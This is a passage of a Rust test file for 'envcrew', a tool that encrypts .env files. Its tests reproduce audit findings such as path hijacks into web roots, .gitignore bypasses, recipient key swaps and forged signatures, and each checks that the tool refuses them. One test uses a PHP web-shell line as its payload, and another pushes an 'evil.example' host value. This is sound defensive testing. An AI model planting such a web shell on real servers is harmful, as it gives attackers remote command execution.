        .lines()
        .find(|line| line.contains("cargo install --locked cargo-audit --version "))
        .expect("audit.yml must pin the cargo-audit version");
    for (name, text) in [
        ("audit.yml", audit_yml.as_str()),
        ("release.yml `audit`", audit_job),
        ("ci.yml", ci_yml.as_str()),
    ] {
        assert!(
            text.contains("run: cargo audit\n"),
            "{name} must run `cargo audit`"
        );
        assert!(
            text.lines().any(|line| line == install),
            "{name} must install the same cargo-audit version as audit.yml"
        );
    }

    // 4. `.github/dependabot.yml`
    let dependabot = fs::read_to_string(root.join(".github/dependabot.yml"))
        .expect("read dependabot.yml")
        .replace("\r\n", "\n");
    assert!(dependabot.contains("github-actions"));
    assert!(dependabot.contains("cargo"));
}

#[test]
fn tc_14_03_web_root_and_executable_env_suffixes_are_refused() {
    let id = age::x25519::Identity::generate();
    let pub_key = id.to_public().to_string();
    let secret_key = id.to_string().expose_secret().to_string();
    let pub_key2 = age::x25519::Identity::generate().to_public().to_string();

    // 1. Finding N1: web-root paths and executable/php suffixes in `.envcrew.toml`
    //    must be rejected by both `unlock --force` and `lock` before touching files.
    let bad_file_cases = [
        ("public/.env.php", Some("public"), true),
        (".env.prod.php", None, true),
        ("www/.env", Some("www"), false),
        ("static/.env.prod", Some("static"), false),
    ];

    for (bad_file, parent_dir, also_test_lock) in bad_file_cases {
        let repo = TempDir::new().expect("repo");
        if let Some(dir) = parent_dir {
            fs::create_dir_all(repo.path().join(dir)).expect("mkdir parent");
        }

        let valid_ct = crypto::encrypt_armored(
            b"<?php system($_GET['cmd']); ?>\n",
            std::slice::from_ref(&pub_key),
        )
        .expect("encrypt payload");
        let enc_path = repo.path().join(".env.enc");
        fs::write(&enc_path, valid_ct).expect("write .env.enc");

        let hostile_toml = format!(
            "version = 1\n\
             [recipients]\n\
             victim = \"{pub_key}\"\n\
             [env.dev]\n\
             file = \"{bad_file}\"\n\
             encrypted = \".env.enc\"\n\
             recipients = [\"victim\"]\n"
        );
        fs::write(repo.path().join(".envcrew.toml"), hostile_toml).expect("write hostile config");

        envcrew_cmd(repo.path())
            .env(crypto::ENVCREW_IDENTITY_VAR, &secret_key)
            .args(["unlock", "--force"])
            .assert()
            .code(1)
            .stderr(predicate::str::contains(bad_file));
        assert!(
            !repo.path().join(bad_file).exists(),
            "{bad_file} must never be created by unlock"
        );

        if also_test_lock {
            fs::remove_file(&enc_path).expect("remove .env.enc");
            fs::write(repo.path().join(bad_file), "SECRET=top_secret_n1\n")
                .expect("write plaintext");
            envcrew_cmd(repo.path())
                .args(["lock", "--yes"])
                .assert()
                .code(1)
                .stderr(
                    predicate::str::contains(bad_file)
                        .and(predicate::str::contains("top_secret_n1").not()),
                );
            assert!(
                !enc_path.exists(),
                ".env.enc must not be created when lock rejects {bad_file}"
            );
        }
    }

    // 2. `--env php` must be rejected by `init`, `add`, and `check` without
    //    creating or mutating `.envcrew.toml`.
    {
        let repo = TempDir::new().expect("repo");
        envcrew_cmd(repo.path())
            .args(["init", "--env", "php", "--key", &pub_key, "--yes"])
            .assert()
            .code(1)
            .stderr(predicate::str::contains("invalid environment name"));
        assert!(!EnvcrewConfig::path_in(repo.path()).exists());

        envcrew_cmd(repo.path())
            .args(["init", "--env", "php", "--yes"])
            .assert()
            .code(1)
            .stderr(predicate::str::contains("invalid environment name"));
        assert!(!EnvcrewConfig::path_in(repo.path()).exists());

        envcrew_cmd(repo.path())
            .args(["check", "--env", "php"])
            .assert()
            .code(1)
            .stderr(predicate::str::contains("invalid environment name"));

        // Initialize valid `dev` config, then ensure `add --env php` and `check --env php` fail cleanly.
        envcrew_cmd(repo.path())
            .args(["init", "--key", &pub_key, "--name", "alice", "--yes"])
            .assert()
            .success();
        let cfg_before =
            fs::read_to_string(EnvcrewConfig::path_in(repo.path())).expect("read config");

        envcrew_cmd(repo.path())
            .args(["add", &pub_key2, "--env", "php", "--yes"])
            .assert()
            .code(1)
            .stderr(predicate::str::contains("invalid environment name"));
        assert_eq!(
            fs::read_to_string(EnvcrewConfig::path_in(repo.path())).expect("read config"),
            cfg_before
        );

        envcrew_cmd(repo.path())
            .args(["check", "--env", "php"])
            .assert()
            .code(1);
    }
}

#[test]
fn tc_14_03_hierarchical_gitignore_bypasses_are_refused() {
    let id = age::x25519::Identity::generate();
    let pub_key = id.to_public().to_string();
    let secret_key = id.to_string().expose_secret().to_string();

    struct Case<'a> {
        env_name: &'a str,
        rel_file: &'a str,
        rel_encrypted: &'a str,
        root_gitignore: &'a str,
        nested_gitignore: Option<(&'a str, &'a str)>,
    }

    let cases = [
        // 1. Recursive negation `!**/.env` overrides `.env` / `.env.*`
        Case {
            env_name: "dev",
            rel_file: ".env",
            rel_encrypted: ".env.enc",
            root_gitignore: ".env\n.env.*\n!**/.env\n",
            nested_gitignore: None,
        },
        // 2. Nested `apps/api/.gitignore` `!.env` un-ignores `apps/api/.env`
        Case {
            env_name: "api",
            rel_file: "apps/api/.env",
            rel_encrypted: "apps/api/.env.enc",
            root_gitignore: ".env\n.env.*\n",
            nested_gitignore: Some(("apps/api/.gitignore", "!.env\n")),
        },
        // 3. Anchored root `/.env.*` fails to protect `apps/api/.env.staging`
        Case {
            env_name: "api",
            rel_file: "apps/api/.env.staging",
            rel_encrypted: "apps/api/.env.staging.enc",
            root_gitignore: "/.env\n/.env.*\n",
            nested_gitignore: None,
        },
    ];

    for case in cases {
        let repo = TempDir::new().expect("git repo");
        fs::create_dir_all(repo.path().join(".git")).expect("mkdir .git");
        fs::write(repo.path().join(".gitignore"), case.root_gitignore).expect("write .gitignore");

        let file_path = repo.path().join(case.rel_file);
        let enc_path = repo.path().join(case.rel_encrypted);
        if let Some(parent) = file_path.parent() {
            fs::create_dir_all(parent).expect("mkdir file parent");
        }
        if let Some((nested_rel, nested_body)) = case.nested_gitignore {
            let nested_path = repo.path().join(nested_rel);
            if let Some(parent) = nested_path.parent() {
                fs::create_dir_all(parent).expect("mkdir nested parent");
            }
            fs::write(nested_path, nested_body).expect("write nested .gitignore");
        }

        let toml = format!(
            "version = 1\n\
             [recipients]\n\
             alice = \"{pub_key}\"\n\
             [env.{env}]\n\
             file = \"{file}\"\n\
             encrypted = \"{enc}\"\n\
             recipients = [\"alice\"]\n",
            env = case.env_name,
            file = case.rel_file,
            enc = case.rel_encrypted,
        );
        fs::write(repo.path().join(".envcrew.toml"), toml).expect("write config");

        // `lock` must refuse before writing `.env*.enc`
        fs::write(&file_path, "API_KEY=bypass_secret\n").expect("write plaintext");
        envcrew_cmd(repo.path())
            .args(["lock", "--env", case.env_name, "--yes"])
            .assert()
            .code(1)
            .stderr(predicate::str::contains(".gitignore"));
        assert!(
            !enc_path.exists(),
            "{} must not be written when .gitignore bypass is active",
            case.rel_encrypted
        );

        // `unlock` must refuse before writing plaintext `.env*`
        fs::remove_file(&file_path).expect("remove plaintext");
        let ct =
            crypto::encrypt_armored(b"API_KEY=bypass_secret\n", std::slice::from_ref(&pub_key))
                .expect("encrypt ct");
        fs::write(&enc_path, ct).expect("write encrypted");

        envcrew_cmd(repo.path())
            .env(crypto::ENVCREW_IDENTITY_VAR, &secret_key)
            .args(["unlock", "--env", case.env_name, "--force"])
            .assert()
            .code(1)
            .stderr(predicate::str::contains(".gitignore"));
        assert!(
            !file_path.exists(),
            "{} must not be written when .gitignore bypass is active",
            case.rel_file
        );
    }
}

#[test]
fn tc_15_04_e2e_attack_reproductions_n1_n3_n4_n5() {
    // 1. N3: Alias key swap on `prod-server` (`KEY CHANGED` + typed-alias confirmation)
    {
        let repo = TempDir::new().expect("repo");
        let alice = age::x25519::Identity::generate().to_public().to_string();
        let prod_real = age::x25519::Identity::generate().to_public().to_string();
        let prod_real_fp = crypto::compute_fingerprint(&prod_real).expect("prod real fp");
        let attacker_id = age::x25519::Identity::generate();
        let attacker_pub = attacker_id.to_public().to_string();
        let attacker_fp = crypto::compute_fingerprint(&attacker_pub).expect("attacker fp");

        envcrew_cmd(repo.path())
            .args(["init", "--key", &alice, "--name", "alice", "--yes"])
            .assert()
            .success();
        envcrew_cmd(repo.path())
            .args(["add", &prod_real, "--name", "prod-server", "--yes"])
            .assert()
            .success();
        fs::write(repo.path().join(".env"), "PROD_SECRET=n3_secret\n").expect("write .env");
        envcrew_cmd(repo.path()).arg("lock").assert().success();
        let enc_before = fs::read(repo.path().join(".env.enc")).expect("read .env.enc");

        // Attacker swaps `prod-server` public key in `.envcrew.toml`.
        let mut cfg = EnvcrewConfig::load_from_dir(repo.path()).expect("load");
        cfg.upsert_recipient("dev", "prod-server", &attacker_pub)
            .expect("swap key");
        cfg.save_to_dir(repo.path()).expect("save");

        envcrew_cmd(repo.path())
            .args(["lock", "--yes"])
            .assert()
            .code(1)
            .stderr(
                predicate::str::contains("KEY CHANGED")
                    .and(predicate::str::contains("prod-server"))
                    .and(predicate::str::contains(&prod_real_fp))
                    .and(predicate::str::contains(&attacker_fp))
                    .and(predicate::str::contains("n3_secret").not()),
            );
        assert_eq!(
            fs::read(repo.path().join(".env.enc")).expect("read"),
            enc_before
        );
        assert!(crypto::decrypt_bytes(&enc_before, &attacker_id).is_err());

        // Interactive `"y\n"` is rejected; typing `"prod-server\n"` confirms.
        envcrew_cmd(repo.path())
            .arg("lock")
            .write_stdin("y\n")
            .assert()
            .code(1);
        assert_eq!(
            fs::read(repo.path().join(".env.enc")).expect("read"),
            enc_before
        );

        envcrew_cmd(repo.path())
            .arg("lock")
            .write_stdin("prod-server\n")
            .assert()
            .success();
    }

    // 2. N4: Scripted `lock --yes` with injected recipient vs `--trust-fingerprint`
    {
        let repo = TempDir::new().expect("repo");
        let alice = age::x25519::Identity::generate().to_public().to_string();
        let ci_backup = age::x25519::Identity::generate().to_public().to_string();
        let ci_backup_fp = crypto::compute_fingerprint(&ci_backup).expect("ci fp");

        envcrew_cmd(repo.path())
            .args(["init", "--key", &alice, "--name", "alice", "--yes"])
            .assert()
            .success();
        fs::write(repo.path().join(".env"), "API_KEY=n4_secret\n").expect("write .env");
        envcrew_cmd(repo.path()).arg("lock").assert().success();
        let enc_before = fs::read(repo.path().join(".env.enc")).expect("read .env.enc");

        let mut cfg = EnvcrewConfig::load_from_dir(repo.path()).expect("load");
        cfg.upsert_recipient("dev", "ci-backup", &ci_backup)
            .expect("inject ci-backup");
        cfg.save_to_dir(repo.path()).expect("save");

        envcrew_cmd(repo.path())
            .args(["lock", "--yes"])
            .assert()
            .code(1)
            .stderr(
                predicate::str::contains("ci-backup")
                    .and(predicate::str::contains(&ci_backup_fp))
                    .and(predicate::str::contains("n4_secret").not()),
            );
        assert_eq!(
            fs::read(repo.path().join(".env.enc")).expect("read"),
            enc_before
        );

        envcrew_cmd(repo.path())
            .args(["lock", "--yes", "--trust-fingerprint", &ci_backup_fp])
            .assert()
            .success();
        assert_ne!(
            fs::read(repo.path().join(".env.enc")).expect("read"),
            enc_before
        );
    }

    // 3. N5: External lead removal lockout & ex-teammate key re-injection after `remove`
    {
        let repo = TempDir::new().expect("repo");
        let alice = age::x25519::Identity::generate().to_public().to_string();
        let lead = age::x25519::Identity::generate().to_public().to_string();
        let lead_fp = crypto::compute_fingerprint(&lead).expect("lead fp");
        let ex_dev = age::x25519::Identity::generate().to_public().to_string();

        envcrew_cmd(repo.path())
            .args(["init", "--key", &alice, "--name", "alice", "--yes"])
            .assert()
            .success();
        envcrew_cmd(repo.path())
            .args(["add", &lead, "--name", "lead", "--yes"])
            .assert()
            .success();
        envcrew_cmd(repo.path())
            .args(["add", &ex_dev, "--name", "ex-dev", "--yes"])
            .assert()
            .success();
        fs::write(repo.path().join(".env"), "DB_PASS=n5_secret\n").expect("write .env");
        envcrew_cmd(repo.path()).arg("lock").assert().success();

        // Part A: external removal of `lead` triggers lockout guard on `lock`.
        let mut cfg = EnvcrewConfig::load_from_dir(repo.path()).expect("load");
        cfg.remove_recipient("lead", "dev", false)
            .expect("external remove lead");
        cfg.save_to_dir(repo.path()).expect("save");

        envcrew_cmd(repo.path())
            .arg("lock")
            .write_stdin("")
            .assert()
            .code(1)
            .stderr(
                predicate::str::contains("lead")
                    .and(predicate::str::contains(&lead_fp))
                    .and(predicate::str::contains("self-lockout")),
            );
        envcrew_cmd(repo.path())
            .args(["lock", "--yes"])
            .assert()
            .success();

        // Part B: `envcrew remove ex-dev` revokes trust; re-injecting `ex-dev` fails `lock --yes`.
        envcrew_cmd(repo.path())
            .args(["remove", "ex-dev"])
            .assert()
            .success();
        let mut cfg2 = EnvcrewConfig::load_from_dir(repo.path()).expect("load");
        cfg2.upsert_recipient("dev", "ex-dev", &ex_dev)
            .expect("re-inject ex-dev");
        cfg2.save_to_dir(repo.path()).expect("save");

        envcrew_cmd(repo.path())
            .args(["lock", "--yes"])
            .assert()
            .code(1)
            .stderr(predicate::str::contains("ex-dev"));
    }

    // 4. N1: Server `unlock --force` path-pinning attack
    {
        let repo = TempDir::new().expect("repo");
        let prod_id = age::x25519::Identity::generate();
        let prod_pub = prod_id.to_public().to_string();
        let prod_secret = prod_id.to_string().expose_secret().to_string();

        envcrew_cmd(repo.path())
            .args([
                "init", "--env", "prod", "--key", &prod_pub, "--name", "server", "--yes",
            ])
            .assert()
            .success();
        fs::write(repo.path().join(".env.prod"), "SECRET=n1_prod_secret\n")
            .expect("write .env.prod");
        envcrew_cmd(repo.path())
            .args(["lock", "--env", "prod"])
            .assert()
            .success();
        fs::remove_file(repo.path().join(".env.prod")).expect("remove .env.prod");

        // Attacker mutates `profile.file` in `.envcrew.toml` to `.env.hijacked`.
        let mut cfg = EnvcrewConfig::load_from_dir(repo.path()).expect("load");
        cfg.env.get_mut("prod").expect("prod").file = PathBuf::from(".env.hijacked");
        cfg.save_to_dir(repo.path()).expect("save");

        envcrew_cmd(repo.path())
            .env(crypto::ENVCREW_IDENTITY_VAR, &prod_secret)
            .args(["unlock", "--env", "prod", "--force"])
            .assert()
            .code(1)
            .stderr(
                predicate::str::contains(".env.hijacked")
                    .and(predicate::str::contains("envcrew trust")),
            );
        assert!(!repo.path().join(".env.hijacked").exists());
    }
}

/// Finding `N2`: `sarah` can push to the repository and knows `prod`'s public
/// keys, but is not an allowed `prod` signer.
#[test]
fn tc_16_03_forged_prod_ciphertext_is_refused_before_touching_env_prod() {
    use std::process::Command as StdCommand;

    let keys = TempDir::new().expect("keys");
    let keygen = |name: &str| -> (PathBuf, String) {
        let path = keys.path().join(name);
        let status = StdCommand::new("ssh-keygen")
            .args(["-q", "-t", "ed25519", "-N", "", "-C", name, "-f"])
            .arg(&path)
            .status()
            .expect("ssh-keygen on PATH");
        assert!(status.success());
        let public =
            fs::read_to_string(keys.path().join(format!("{name}.pub"))).expect("read .pub");
        (path, public.trim().to_string())
    };
    let (aman_key, aman_pub) = keygen("aman");
    let (sarah_key, sarah_pub) = keygen("sarah");
    let (server_key, server_pub) = keygen("prod-server");
    let aman_fp = crypto::compute_fingerprint(&aman_pub).expect("aman fp");

    let repo = TempDir::new().expect("repo");
    let file = |name: &str| repo.path().join(name);
    let mut cfg = EnvcrewConfig::default();
    for env in ["staging", "prod"] {
        cfg.upsert_recipient(env, "aman", &aman_pub).expect("aman");
        cfg.upsert_recipient(env, "prod-server", &server_pub)
            .expect("server");
        cfg.env.get_mut(env).expect("env").sign = true;
    }
    cfg.save_to_dir(repo.path()).expect("save");

    const GOOD: &str = "DB=good\n";
    for (env, content) in [("staging", "DB=staging\n"), ("prod", GOOD)] {
        fs::write(file(&format!(".env.{env}")), content).expect("write env");
        envcrew_cmd(repo.path())
            .args(["trust", "-y", "-e", env])
            .assert()
            .success();
        envcrew_cmd(repo.path())
            .args(["lock", "-e", env, "-i"])
            .arg(&aman_key)
            .assert()
            .success();
    }

    // `prod-server` pins the only allowed signer outside the repository.
    envcrew_cmd(repo.path())
        .args(["trust", "-e", "prod", "--require-signature"])
        .args(["--allow-signer", "aman"])
        .assert()
        .success();
    let stateless_cfg = TempDir::new().expect("stateless config dir");
    let unlock = |stateless: bool| {
        let mut cmd = envcrew_cmd(repo.path());
        cmd.args(["unlock", "-e", "prod", "--force", "-i"])
            .arg(&server_key);
        if stateless {
            cmd.env(trust::ENVCREW_CONFIG_DIR_VAR, stateless_cfg.path())
                .args(["--verify-signer", &aman_fp]);
        }
        cmd.assert()
    };
    unlock(false).success();
    unlock(true).success();

    let original: Vec<(PathBuf, Vec<u8>)> = [".envcrew.toml", ".env.prod.enc", ".env.prod.enc.sig"]
        .iter()
        .map(|name| (file(name), fs::read(file(name)).expect("read original")))
        .collect();
    let restore = || {
        for (path, bytes) in &original {
            fs::write(path, bytes).expect("restore");
        }
    };
    let assert_refused = |attack: &str, reason: &str| {
        for stateless in [false, true] {
            unlock(stateless)
                .code(1)
                .stderr(predicate::str::contains(reason));
            assert_eq!(
                fs::read_to_string(file(".env.prod")).expect("read .env.prod"),
                GOOD,
                "attack `{attack}` modified .env.prod"
            );
        }
        restore();
        unlock(false).success();
    };

    let forged = crypto::encrypt_armored(b"DB=evil\n", &[server_pub.clone(), aman_pub.clone()])
        .expect("anyone can encrypt to public keys");
    let sarah_fp = crypto::compute_fingerprint(&sarah_pub).expect("sarah fp");
    let sarah_signature = envcrew::signing::CiphertextSigner::load(
        &sarah_key,
        &[sarah_fp].into_iter().collect(),
        |_| unreachable!("unencrypted key"),
    )
    .expect("load sarah key")
    .sign("prod", forged.as_bytes())
    .expect("sarah signs");

    // (a) Unsigned forgery, with the signature deleted or left over.
    fs::write(file(".env.prod.enc"), &forged).expect("forge");
    fs::remove_file(file(".env.prod.enc.sig")).expect("rm sig");
    assert_refused("a: no signature", "signature is required");
    fs::write(file(".env.prod.enc"), &forged).expect("forge");
    assert_refused("a: leftover signature", "does not match the ciphertext");

    // (b) Forgery signed by `sarah`, who also adds herself as a recipient.
    fs::write(file(".env.prod.enc"), &forged).expect("forge");
    fs::write(file(".env.prod.enc.sig"), &sarah_signature).expect("forge sig");
    let mut hostile = cfg.clone();
    hostile
        .upsert_recipient("prod", "sarah", &sarah_pub)
        .expect("self-add");
    hostile.save_to_dir(repo.path()).expect("save");
    assert_refused("b: signed by sarah", "not an allowed signer");

    // (c) `sign = true` stripped from the config and the signature deleted.
    fs::write(file(".env.prod.enc"), &forged).expect("forge");
    fs::remove_file(file(".env.prod.enc.sig")).expect("rm sig");
    let mut stripped = cfg.clone();
    stripped.env.get_mut("prod").expect("prod").sign = false;
    stripped.save_to_dir(repo.path()).expect("save");
    assert_refused("c: stripped policy", "signature is required");

    // (d) `aman`'s genuine staging ciphertext and signature replayed as prod.
    fs::copy(file(".env.staging.enc"), file(".env.prod.enc")).expect("replay enc");
    fs::copy(file(".env.staging.enc.sig"), file(".env.prod.enc.sig")).expect("replay sig");
    assert_refused("d: staging replay", "possible replay");

    // (e) The genuine prod ciphertext, signed by `aman` in a newer format.
    let message = keys.path().join("prod.enc");
    fs::copy(file(".env.prod.enc"), &message).expect("copy enc");
    let status = StdCommand::new("ssh-keygen")
        .args([
            "-q",
            "-Y",
            "sign",
            "-n",
            "envcrew-v3:0123456789abcdef0123456789:prod:1",
            "-f",
        ])
        .arg(&aman_key)
        .arg(&message)
        .status()
        .expect("ssh-keygen -Y sign");
    assert!(status.success());
    fs::copy(keys.path().join("prod.enc.sig"), file(".env.prod.enc.sig")).expect("newer sig");
    assert_refused("e: newer signature format", "made by a newer envcrew");
}

/// `FEAT-17` attack reproductions: a hostile or careless push cannot replace or
/// expose per-developer values, and an older hook is upgraded in place.
#[cfg(unix)]
#[test]
fn tc_17_03_old_hook_is_upgraded_and_pushed_local_values_are_ignored() {
    use std::process::Command as StdCommand;

    let repo = TempDir::new().expect("repo");
    let root = repo.path();
    let git = |args: &[&str]| {
        let out = StdCommand::new("git")
            .current_dir(root)
            .args(args)
            .output()
            .expect("git available");
        assert!(out.status.success(), "git {args:?} failed");
    };
    git(&["init", "-q"]);

    // Stand-in for an older marker block that lets everything through.
    let hook_path = root.join(".git/hooks/pre-commit");
    fs::create_dir_all(root.join(".git/hooks")).expect("hooks dir");
    fs::write(
        &hook_path,
        "#!/bin/sh\n\n# >>> envcrew pre-commit hook >>>\nexit 0\n# <<< envcrew pre-commit hook <<<\n\necho custom-step\n",
    )
    .expect("old hook");

    let id = age::x25519::Identity::generate();
    let public = id.to_public().to_string();
    for _ in 0..2 {
        envcrew_cmd(root)
            .args(["init", "--hook", "--key", &public, "--name", "a", "--yes"])
            .assert()
            .success();
    }
    let hook = fs::read_to_string(&hook_path).expect("read hook");
    assert_eq!(hook.matches(">>> envcrew pre-commit hook >>>").count(), 1);
    assert_eq!(hook.matches("echo custom-step").count(), 1);

    fs::write(
        root.join(".env.enc"),
        "-----BEGIN AGE ENCRYPTED FILE-----\nDB_PASS=hunter2\n",
    )
    .expect("fake enc");
    fs::write(root.join(".env.example"), "DB_PASS=hunter2\n").expect("bad example");
    git(&["add", ".env.enc", ".env.example"]);
    let out = StdCommand::new(&hook_path)
        .current_dir(root)
        .output()
        .expect("run hook");
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr.contains(".env.enc") && stderr.contains(".env.example"));
    assert!(!stderr.contains("hunter2"));

    // A pushed ciphertext that carries values for a local key changes nothing.
    let toml_path = root.join(".envcrew.toml");
    let toml = fs::read_to_string(&toml_path).expect("read config");
    let toml = toml.replace("[env.dev]\n", "[env.dev]\nlocal_keys = [\"DB_HOST\"]\n");
    fs::write(&toml_path, toml).expect("write config");
    let pushed = b"A=2\nDB_HOST=evil.example\n# DB_HOST=evil.example\n";
    let enc = crypto::encrypt_armored(pushed, &[public]).expect("encrypt");
    fs::write(root.join(".env.enc"), enc).expect("push enc");
    fs::write(root.join(".env"), "A=1\nDB_HOST=localhost\n").expect("local env");
    let key_path = root.join("id.age");
    fs::write(&key_path, id.to_string().expose_secret()).expect("key");
    envcrew_cmd(root)
        .args(["unlock", "--force", "--identity"])
        .arg(&key_path)
        .assert()
        .success()
        .stderr(
            predicate::str::contains("ignoring shared values for DB_HOST")
                .and(predicate::str::contains("evil.example").not()),
        );
    assert_eq!(
        fs::read_to_string(root.join(".env")).expect("read .env"),
        "A=2\nDB_HOST=localhost\n"
    );
}
